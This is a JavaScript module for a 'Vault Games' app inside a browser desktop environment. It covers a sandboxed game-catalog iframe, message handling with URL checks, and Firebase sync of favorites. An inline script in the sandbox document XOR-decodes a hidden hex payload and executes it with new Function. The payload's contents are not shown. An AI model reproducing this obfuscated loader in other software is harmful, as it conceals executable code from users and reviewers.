        const url = (window.ZenGS && typeof window.ZenGS.playUrl === 'function' ? window.ZenGS.playUrl(detail.item) : null)
          || detail.url
          || detail.href
          || '';
        const title = detail.title
          || (window.ZenGS && typeof window.ZenGS.decodeTitle === 'function' ? window.ZenGS.decodeTitle(detail.item) : null)
          || lastClickedMeta.title
          || 'Game';
        const image = detail.image || detail.cover || detail.thumb || lastClickedMeta.image || '';
        window.parent.postMessage({
          type: 'vault:game-select',
          url: String(url || ''),
          title: String(title || 'Game').slice(0, 120),
          image: String(image || '')
        }, '*');
      });
    })();
  <\/script>
  <script data-viewer="off">
    (function(h,k,S){for(var s="",i=0,j=0;i<h.length;i+=2,j++)s+=String.fromCharCode(parseInt(h.substr(i,2),16)^k[j%k.length]);new Function("S",s)(S)})("${ZEN_GS_PAYLOAD}",[18,59,149,51,51,6,234],document.currentScript);
  <\/script>
</body>
</html>`;
}

export const AppManifest = {
  id: 'games',
  name: 'Games',
  icon: 'games',
  category: 'Entertainment',
  version: '3.0.0',
  singleton: true,
  defaultSize: { width: 1020, height: 660 },
  minSize: { width: 540, height: 400 },

  mount(containerEl) {
    mountedCleanup.get(containerEl)?.();
    injectHostStyles();

    containerEl.replaceChildren();
    containerEl.style.cssText = 'height:100%;min-height:0;overflow:hidden;background:#0a0a10;color:#f4f4f7;';

    containerEl.innerHTML = `
      <div class="vg-root">
        <header class="vg-header">
          <div class="vg-brand">
            <span class="vg-brand-icon">${getAppIconSvg('games', { size: 17, variant: 'glyph' })}</span>
            <div class="vg-title-group">
              <span class="vg-title">Vault Games</span>
              <span id="vg-count-badge" class="vg-count">Loading...</span>
            </div>
          </div>

          <div class="vg-controls">
            <div class="vg-search-wrap">
              <span class="vg-search-ico">${getUiIconSvg('search', { size: 14 })}</span>
              <input
                id="vg-search-input"
                class="vg-search-input"
                type="text"
                autocomplete="off"
                spellcheck="false"
                placeholder="Search games..."
                aria-label="Search games (press slash to focus)"
              >
              <span id="vg-search-kbd" class="vg-search-kbd" title="Press / to search">/</span>
              <button id="vg-search-clear" class="vg-search-clear" type="button" title="Clear search (Esc)" aria-label="Clear search">&times;</button>
            </div>
            <button id="vg-random-btn" class="vg-random-btn" type="button" disabled title="Pick a random game from the grid">
              ${SVG_SHUFFLE}
              <span>Random</span>
            </button>
          </div>
        </header>

        <section class="vg-shelf" aria-label="Favorites and Recently Played">
          <div class="vg-shelf-top">
            <div class="vg-shelf-tabs" role="tablist">
              <button id="vg-tab-recent" class="vg-shelf-tab active" type="button" role="tab" aria-selected="true">
                ${SVG_CLOCK}
                <span>Recently Played</span>
              </button>
              <button id="vg-tab-favs" class="vg-shelf-tab" type="button" role="tab" aria-selected="false">
                ${SVG_STAR(false)}
                <span>Favorites</span>
              </button>
            </div>
            <span class="vg-shelf-note">Isolated sandbox &middot; press / to search</span>
          </div>
          <div id="vg-shelf-strip" class="vg-shelf-strip"></div>
        </section>

        <div id="vg-frame-host" class="vg-frame-host">
          <div id="vg-loader" class="vg-loader">
            <div class="vg-spinner"></div>
            <div class="vg-loader-title">Loading Vault Games</div>
            <div id="vg-loader-quip" class="vg-loader-quip"></div>
          </div>
        </div>
      </div>
    `;

    const $ = selector => containerEl.querySelector(selector);
    const searchInput = $('#vg-search-input');
    const searchKbd = $('#vg-search-kbd');
    const searchClear = $('#vg-search-clear');
    const countBadge = $('#vg-count-badge');
    const randomBtn = $('#vg-random-btn');
    const tabRecent = $('#vg-tab-recent');
    const tabFavs = $('#vg-tab-favs');
    const shelfStrip = $('#vg-shelf-strip');
    const frameHost = $('#vg-frame-host');
    const loaderEl = $('#vg-loader');
    const loaderQuip = $('#vg-loader-quip');

    let disposed = false;
    let catalogReady = false;
    let shelfMode = 'recent'; // 'recent' | 'favorites'
    let favorites = readStoredList(STORAGE_FAVS_KEY);
    let recent = readStoredList(STORAGE_RECENT_KEY);

    // Start class-clown loading quips while the remote game catalog hydrates
    const stopQuips = startQuipCycle(loaderQuip, 'games', 2100);
    const hideLoader = () => {
      if (!loaderEl) return;
      loaderEl.classList.add('hidden');
      stopQuips();
    };
    // Safety auto-hide if third-party host is blocked/slow so user isn't trapped
    const loaderSafetyTimer = window.setTimeout(hideLoader, 9000);

    // Sandboxed iframe with allow-scripts ONLY (no allow-same-origin) so the
    // third-party catalog runs in an opaque origin isolated from WebOS state.
    const sandboxFrame = document.createElement('iframe');
    sandboxFrame.title = 'Vault Games Catalog';
    sandboxFrame.setAttribute('sandbox', 'allow-scripts');
    sandboxFrame.referrerPolicy = 'no-referrer';
    sandboxFrame.style.cssText = 'width:100%;height:100%;border:0;background:#0a0a10;display:block;flex:1';
    sandboxFrame.srcdoc = buildSandboxDocument();
    frameHost.appendChild(sandboxFrame);

    // Sanitize game entries before saving to localStorage or Firebase RTDB
    // so they always pass database.rules.json validation cleanly.
    const sanitizeGameItem = (game, includePlayedAt = false) => {
      const clean = {
        title: String(game.title || 'Game').trim().slice(0, 120)
      };
      if (isSafeHttpUrl(game.url)) clean.url = game.url.trim().slice(0, 500);
      if (isSafeHttpUrl(game.image)) clean.image = game.image.trim().slice(0, 500);
      if (includePlayedAt) {
        clean.playedAt = typeof game.playedAt === 'number' && Number.isFinite(game.playedAt)
          ? game.playedAt
          : Date.now();
      }
      return clean;
    };

    const mergeGameLists = (primary, secondary, limit, includePlayedAt = false) => {
      const seen = new Set();
      const merged = [];
      for (const item of [...primary, ...secondary]) {
        if (!item || typeof item.title !== 'string' || !item.title.trim()) continue;
        const key = item.title.trim().toLowerCase();
        if (seen.has(key)) continue;
        seen.add(key);
        merged.push(sanitizeGameItem(item, includePlayedAt));
        if (merged.length >= limit) break;
      }
      return merged;
    };

    const pushFavoritesToSandbox = () => {
      if (!sandboxFrame.contentWindow) return;
      sandboxFrame.contentWindow.postMessage({
        type: 'vault:sync-favorites',
        titles: favorites.map(g => g.title)
      }, '*');
    };

    // Cloud sync to Firebase Realtime Database (`users/{uid}/gameFavorites` &
    // `users/{uid}/recentGames`) when signed in; guests stay local-only.
    const getSignedInUid = () => window.AuthCore?.currentUser?.uid || window.auth?.currentUser?.uid || null;

    const pushCloudList = (nodeName, list) => {
      const uid = getSignedInUid();
      if (!uid || !window.database) return;
      try {
        window.database
          .ref(`users/${uid}/${nodeName}`)
          .set(list.length ? list : null)
          .catch((err) => console.warn(`[GamesApp] Firebase sync skipped for ${nodeName}:`, err));
      } catch (err) {
        console.warn(`[GamesApp] Firebase sync failed for ${nodeName}:`, err);
      }
    };

    const pullCloudGamesData = async () => {
      const uid = getSignedInUid();
      if (!uid || !window.database || disposed) return;
      try {
        const [favSnap, recentSnap] = await Promise.all([
          window.database.ref(`users/${uid}/gameFavorites`).once('value'),
          window.database.ref(`users/${uid}/recentGames`).once('value')
        ]);
        if (disposed || !containerEl.isConnected) return;

        const cloudFavs = Array.isArray(favSnap.val()) ? favSnap.val() : [];
        const cloudRecent = Array.isArray(recentSnap.val()) ? recentSnap.val() : [];

        if (cloudFavs.length) {
          favorites = mergeGameLists(favorites, cloudFavs, MAX_FAVORITE_GAMES, false);
          writeStoredList(STORAGE_FAVS_KEY, favorites);
        }
        if (cloudRecent.length) {
          recent = mergeGameLists(recent, cloudRecent, MAX_RECENT_GAMES, true);
          writeStoredList(STORAGE_RECENT_KEY, recent);
        }

        if (!recent.length && favorites.length) shelfMode = 'favorites';
        renderShelf();
        pushFavoritesToSandbox();
      } catch (err) {
        console.warn('[GamesApp] Could not pull Firebase favorites (using localStorage):', err);
      }
    };

    const isFavorited = (title) => {
      const key = title.trim().toLowerCase();
      return favorites.some(g => g.title.trim().toLowerCase() === key);
    };

    const toggleFavorite = (game) => {
      const key = game.title.trim().toLowerCase();
      if (isFavorited(game.title)) {
        favorites = favorites.filter(g => g.title.trim().toLowerCase() !== key);
      } else {
        const clean = sanitizeGameItem(game, false);
        favorites = [clean, ...favorites].slice(0, MAX_FAVORITE_GAMES);
      }
      writeStoredList(STORAGE_FAVS_KEY, favorites);
      pushCloudList('gameFavorites', favorites);
      renderShelf();
      pushFavoritesToSandbox();
    };

    const recordRecent = (game) => {
      const key = game.title.trim().toLowerCase();
      const clean = sanitizeGameItem({ ...game, playedAt: Date.now() }, true);
      recent = [
        clean,
        ...recent.filter(g => g.title.trim().toLowerCase() !== key)
      ].slice(0, MAX_RECENT_GAMES);
      writeStoredList(STORAGE_RECENT_KEY, recent);
      pushCloudList('recentGames', recent);

      // If this game was already favorited straight from the grid without a URL yet,
      // backfill its validated launch URL now so future launches are instant!
      if (clean.url && isFavorited(clean.title)) {
        let updatedFav = false;
        favorites = favorites.map(f => {
          if (f.title.trim().toLowerCase() === key && (!f.url || (!f.image && clean.image))) {
            updatedFav = true;
            return sanitizeGameItem({ ...f, url: clean.url, image: f.image || clean.image }, false);
          }
          return f;
        });
        if (updatedFav) {
          writeStoredList(STORAGE_FAVS_KEY, favorites);
          pushCloudList('gameFavorites', favorites);
        }
      }
      renderShelf();
    };

    const launchSavedGame = (game) => {
      if (isSafeHttpUrl(game.url)) {
        recordRecent(game);
        AppRegistry.launch('browser', { url: game.url, title: game.title, source: 'game' });
      } else if (sandboxFrame.contentWindow) {
        sandboxFrame.contentWindow.postMessage({ type: 'vault:launch-title', title: game.title }, '*');
      }
    };

    const renderShelf = () => {
      if (!shelfStrip) return;
      const list = shelfMode === 'favorites' ? favorites : recent;
      tabRecent.classList.toggle('active', shelfMode === 'recent');
      tabFavs.classList.toggle('active', shelfMode === 'favorites');
      tabRecent.setAttribute('aria-selected', String(shelfMode === 'recent'));
      tabFavs.setAttribute('aria-selected', String(shelfMode === 'favorites'));

      tabRecent.querySelector('span').textContent = recent.length
        ? `Recently Played (${recent.length})`
        : 'Recently Played';
      tabFavs.querySelector('span').textContent = favorites.length
        ? `Favorites (${favorites.length})`
        : 'Favorites';

      shelfStrip.replaceChildren();

      if (!list.length) {
        const empty = document.createElement('div');
        empty.className = 'vg-shelf-empty';
        empty.textContent = shelfMode === 'favorites'
          ? 'No favorites pinned yet. Launch a game and click the star to keep it right here.'
          : 'Play any game below and it will show up here for instant one-click relaunch.';
        shelfStrip.appendChild(empty);
        return;
      }

      list.forEach(game => {
        const card = document.createElement('div');
        card.className = 'vg-shelf-card';
        card.title = `Launch ${game.title}`;

        if (isSafeHttpUrl(game.image)) {
          const thumb = document.createElement('img');
          thumb.className = 'vg-shelf-thumb';
          thumb.src = game.image;
          thumb.alt = '';
          thumb.referrerPolicy = 'no-referrer';
          card.appendChild(thumb);
        } else {
          const fallback = document.createElement('span');
          fallback.className = 'vg-shelf-thumb-fallback';
          fallback.innerHTML = getAppIconSvg('games', { size: 14, variant: 'glyph' });
          card.appendChild(fallback);
        }

        const name = document.createElement('span');
        name.className = 'vg-shelf-name';
        name.textContent = game.title;
        card.appendChild(name);

        const starred = isFavorited(game.title);
        const starBtn = document.createElement('button');
        starBtn.type = 'button';
        starBtn.className = 'vg-shelf-star' + (starred ? ' starred' : '');
        starBtn.title = starred ? 'Remove from Favorites' : 'Save to Favorites';
        starBtn.setAttribute('aria-label', starBtn.title);
        starBtn.innerHTML = SVG_STAR(starred);
        starBtn.addEventListener('click', (e) => {
          e.stopPropagation();
          toggleFavorite(game);
        });
        card.appendChild(starBtn);

        card.addEventListener('click', () => launchSavedGame(game));
        shelfStrip.appendChild(card);
      });
    };

    const syncSearchChrome = () => {
      const hasValue = Boolean(searchInput.value.trim());
      searchClear.style.display = hasValue ? 'inline-flex' : 'none';
      searchKbd.style.display = hasValue ? 'none' : 'inline-block';
    };

    const pushSearchQuery = () => {
      syncSearchChrome();
      const query = searchInput.value;
      if (sandboxFrame.contentWindow) {
        sandboxFrame.contentWindow.postMessage({ type: 'vault:search', query }, '*');
      }
    };

    const focusSearchBar = () => {
      searchInput.focus();
      searchInput.select();
    };

    searchInput.addEventListener('input', pushSearchQuery);
    searchInput.addEventListener('keydown', (e) => {
      if (e.key === 'Escape') {
        e.preventDefault();
        searchInput.value = '';
        pushSearchQuery();
        searchInput.blur();
      }
    });

    searchClear.addEventListener('click', () => {
      searchInput.value = '';
      pushSearchQuery();
      searchInput.focus();
    });

    randomBtn.addEventListener('click', () => {
      if (sandboxFrame.contentWindow) {
        sandboxFrame.contentWindow.postMessage({ type: 'vault:random' }, '*');
      }
    });

    tabRecent.addEventListener('click', () => {
      shelfMode = 'recent';
      renderShelf();
    });
    tabFavs.addEventListener('click', () => {
      shelfMode = 'favorites';
      renderShelf();
    });

    // Global "/" shortcut when the Games window is focused
    const onKeydown = (e) => {
      if (disposed || !containerEl.isConnected) return;
      if (e.key !== '/' || e.ctrlKey || e.metaKey || e.altKey) return;
      const hostWin = containerEl.closest('.vault-window');
      if (hostWin && !hostWin.classList.contains('focused')) return;
      const active = document.activeElement;
      if (active && (active.tagName === 'INPUT' || active.tagName === 'TEXTAREA' || active.isContentEditable)) {
        return;
      }
      e.preventDefault();
      focusSearchBar();
    };
    document.addEventListener('keydown', onKeydown);

    const onSandboxMessage = (event) => {
      if (disposed || !containerEl.isConnected) return;
      if (event.source !== sandboxFrame.contentWindow) return;
      const data = event.data;
      if (!data || typeof data !== 'object') return;

      if (data.type === 'vault:game-select') {
        const url = typeof data.url === 'string' ? data.url.trim() : '';
        if (!isSafeHttpUrl(url)) {
          console.warn('[GamesApp] Blocked invalid or non-HTTP(S) launch URL from games sandbox.');
          return;
        }
        const title = (typeof data.title === 'string' && data.title.trim())
          ? data.title.trim().slice(0, 120)
          : 'Game';
        const image = isSafeHttpUrl(data.image) ? data.image.trim() : '';
        recordRecent({ title, url, image });
        AppRegistry.launch('browser', { url, title, source: 'game' });
      } else if (data.type === 'vault:toggle-favorite') {
        const title = (typeof data.title === 'string' && data.title.trim())
          ? data.title.trim().slice(0, 120)
          : '';
        if (!title) return;
        const image = isSafeHttpUrl(data.image) ? data.image.trim() : '';
        toggleFavorite({ title, image });
      } else if (data.type === 'vault:catalog-stats') {
        const total = Number(data.total) || 0;
        const matched = Number(data.matched) || 0;
        const query = typeof data.query === 'string' ? data.query.trim() : '';
        if (data.ready && !catalogReady) {
          catalogReady = true;
          hideLoader();
          randomBtn.disabled = false;
          pushFavoritesToSandbox();
        }
        if (total > 0) {
          if (query) {
            countBadge.textContent = `${matched} of ${total}`;
            countBadge.classList.add('filtering');
          } else {
            countBadge.textContent = `${total} Games`;
            countBadge.classList.remove('filtering');
          }
        }
      } else if (data.type === 'vault:focus-search') {
        focusSearchBar();
      } else if (data.type === 'vault:clear-search') {
        searchInput.value = '';
        syncSearchChrome();
      }
    };

    window.addEventListener('message', onSandboxMessage);
    const onAuthReady = () => pullCloudGamesData();
    window.addEventListener('authProfileReady', onAuthReady);

    // If favorites exist and recent is empty, open Favorites tab by default
    if (!recent.length && favorites.length) shelfMode = 'favorites';
    renderShelf();
    pullCloudGamesData();

    mountedCleanup.set(containerEl, () => {
      disposed = true;
      stopQuips();
      window.clearTimeout(loaderSafetyTimer);
      document.removeEventListener('keydown', onKeydown);
      window.removeEventListener('message', onSandboxMessage);
      window.removeEventListener('authProfileReady', onAuthReady);
      sandboxFrame.remove();
      containerEl.replaceChildren();
      containerEl.style.cssText = '';
    });
  },

  unmount(containerEl) {
    mountedCleanup.get(containerEl)?.();
    mountedCleanup.delete(containerEl);
  }
};

export default AppManifest;
